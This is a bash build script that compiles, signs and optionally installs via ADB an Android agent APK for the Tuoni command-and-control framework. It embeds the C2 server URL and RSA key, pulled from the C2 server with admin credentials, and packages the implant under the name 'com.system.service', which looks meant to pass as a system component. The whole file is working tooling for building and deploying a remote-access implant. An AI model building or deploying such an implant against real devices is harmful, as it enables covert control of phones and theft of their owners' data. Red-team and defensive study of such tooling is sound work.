#!/bin/bash
# Build the Tuoni Android Agent APK.
#
# Usage (fully automatic — C2 URL and RSA key pulled from Tuoni):
#   ./build.sh --tuoni https://192.168.1.100:8443 --user admin --pass PASSWORD
#
# Usage (explicit C2 URL):
#   ./build.sh --c2 http://192.168.1.100:4444 \
#              --tuoni https://192.168.1.100:8443 \
#              --user admin --pass PASSWORD
#
# Usage (key already extracted, C2 URL known):
#   ./build.sh --c2 http://192.168.1.100:4444
#
# Optional:
#   --install [--adb-serial <serial>]   install + start on a connected device
#
# Requirements:
#   - Android SDK with build-tools 35.0.0  (ANDROID_SDK env var)
#   - Android NDK 25+                      (NDK env var)
#   - JDK 21                               (JAVAC / KEYTOOL env vars)
#   - Go 1.21+
#   - Python 3.9+ (only for --tuoni key extraction)

set -e

ANDROID_SDK=${ANDROID_SDK:-$HOME/Android/Sdk}
BUILD_TOOLS=$ANDROID_SDK/build-tools/35.0.0
ANDROID_JAR=$ANDROID_SDK/platforms/android-35/android.jar
JAVAC=${JAVAC:-javac}
KEYTOOL=${KEYTOOL:-keytool}
D8=$BUILD_TOOLS/d8
AAPT2=$BUILD_TOOLS/aapt2
APKSIGNER=$BUILD_TOOLS/apksigner

NDK=${NDK:-$ANDROID_SDK/ndk/25.2.9519653}
NDK_CC=$NDK/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android26-clang

SCRIPT_DIR=$(cd "$(dirname "$0")" && pwd)
BUILD_DIR=$SCRIPT_DIR/build

C2_URL=""
TUONI_URL=""
TUONI_USER="admin"
TUONI_PASS=""
DO_INSTALL=0
ADB_SERIAL=""

while [[ $# -gt 0 ]]; do
  case "$1" in
    --c2)         C2_URL="$2";     shift 2 ;;
    --tuoni)      TUONI_URL="$2";  shift 2 ;;
    --user)       TUONI_USER="$2"; shift 2 ;;
    --pass)       TUONI_PASS="$2"; shift 2 ;;
    --install)    DO_INSTALL=1;    shift   ;;
    --adb-serial) ADB_SERIAL="$2"; shift 2 ;;
    *) echo "Unknown argument: $1"; exit 1 ;;
  esac
done

if [[ -z "$C2_URL" && -z "$TUONI_URL" ]]; then
  echo "Error: provide --c2 <url>, or --tuoni <url> so the C2 address is auto-detected from Tuoni."
  exit 1
fi

ADB="adb"
[[ -n "$ADB_SERIAL" ]] && ADB="adb -s $ADB_SERIAL"

# ── Step 1: Extract RSA key (if --tuoni was given) ────────────────────────────

KEY_GO="$SCRIPT_DIR/agent/jni/key.go"

if [[ -n "$TUONI_URL" ]]; then
  if [[ -z "$TUONI_PASS" ]]; then
    echo "Error: --pass is required when using --tuoni"
    exit 1
  fi
  echo "[*] Extracting RSA public key from Tuoni server..."
  EXTRACT_ARGS=(--tuoni "$TUONI_URL" --user "$TUONI_USER" --pass "$TUONI_PASS" --out "$KEY_GO")
  [[ -n "$C2_URL" ]] && EXTRACT_ARGS+=(--c2 "$C2_URL")
  python3 "$SCRIPT_DIR/scripts/extract-key.py" "${EXTRACT_ARGS[@]}"
  # If --c2 was not set, read back the auto-detected URL written into key.go
  if [[ -z "$C2_URL" ]]; then
    C2_URL=$(python3 -c "
import ast, re, sys
src = open('$KEY_GO').read()
m = re.search(r'var serverURL\s*=\s*\"([^\"]+)\"', src)
print(m.group(1) if m else '')
")
    echo "[*] Using auto-detected C2 URL: $C2_URL"
  fi
else
  # Warn if the key.go still has the placeholder
  if grep -q "PLACEHOLDER" "$KEY_GO" 2>/dev/null; then
    echo "Warning: agent/jni/key.go contains a placeholder RSA key."
    echo "         The built APK will NOT connect to any real Tuoni server."
    echo "         Run with --tuoni <url> --pass <pass> to extract the real key."
    echo ""
  fi
fi

# ── Step 2: Build ─────────────────────────────────────────────────────────────

echo "[*] C2 URL: $C2_URL"
echo "[*] Cleaning build dir"
rm -rf "$BUILD_DIR"
mkdir -p "$BUILD_DIR/out/classes" "$BUILD_DIR/out/lib/arm64-v8a"

# Generate signing keystore if missing
if [ ! -f "$SCRIPT_DIR/debug.keystore" ]; then
  echo "[*] Generating debug keystore"
  $KEYTOOL -genkeypair \
    -keystore "$SCRIPT_DIR/debug.keystore" \
    -alias androiddebugkey -keypass android -storepass android \
    -dname "CN=Android Debug,O=Android,C=US" \
    -keyalg RSA -keysize 2048 -validity 10000 -storetype PKCS12
fi

OUT="$BUILD_DIR/out"

echo "[*] Building Go JNI library (libagent.so)"
( cd "$SCRIPT_DIR/agent" && \
  CGO_ENABLED=1 CC=$NDK_CC GOARCH=arm64 GOOS=android \
  go build \
    -ldflags "-X main.serverURL=$C2_URL" \
    -buildmode=c-shared \
    -o "$OUT/lib/arm64-v8a/libagent.so" \
    ./jni/ )
echo "    $(wc -c < "$OUT/lib/arm64-v8a/libagent.so") bytes"

echo "[*] Compiling Java harness"
$JAVAC --release 14 -cp "$ANDROID_JAR" \
  -d "$OUT/classes" \
  "$SCRIPT_DIR/apk/src/com/system/service/"*.java

echo "[*] DEX"
$D8 --release --min-api 26 --lib "$ANDROID_JAR" --output "$OUT/" \
  $(find "$OUT/classes" -name "*.class")

echo "[*] AAPT2 link"
$AAPT2 link \
  --manifest "$SCRIPT_DIR/apk/AndroidManifest.xml" \
  -I "$ANDROID_JAR" \
  --min-sdk-version 26 --target-sdk-version 35 \
  -o "$OUT/package.apk"

echo "[*] Packaging"
cd "$OUT"
zip -j package.apk classes.dex
zip package.apk lib/arm64-v8a/libagent.so

echo "[*] Signing"
$APKSIGNER sign \
  --ks "$SCRIPT_DIR/debug.keystore" \
  --ks-pass pass:android --key-pass pass:android \
  --ks-key-alias androiddebugkey \
  --out "$SCRIPT_DIR/agent.apk" \
  "$OUT/package.apk"

echo "[+] Built: $SCRIPT_DIR/agent.apk ($(wc -c < "$SCRIPT_DIR/agent.apk") bytes)"

if [[ "$DO_INSTALL" == "1" ]]; then
  echo "[*] Installing agent APK via ADB"
  $ADB install -r "$SCRIPT_DIR/agent.apk"
  echo "[*] Starting agent service"
  $ADB shell am start -n com.system.service/.MainActivity
  echo "[+] Agent deployed. Logcat:"
  echo "    $ADB logcat -s 'System.err'"
fi
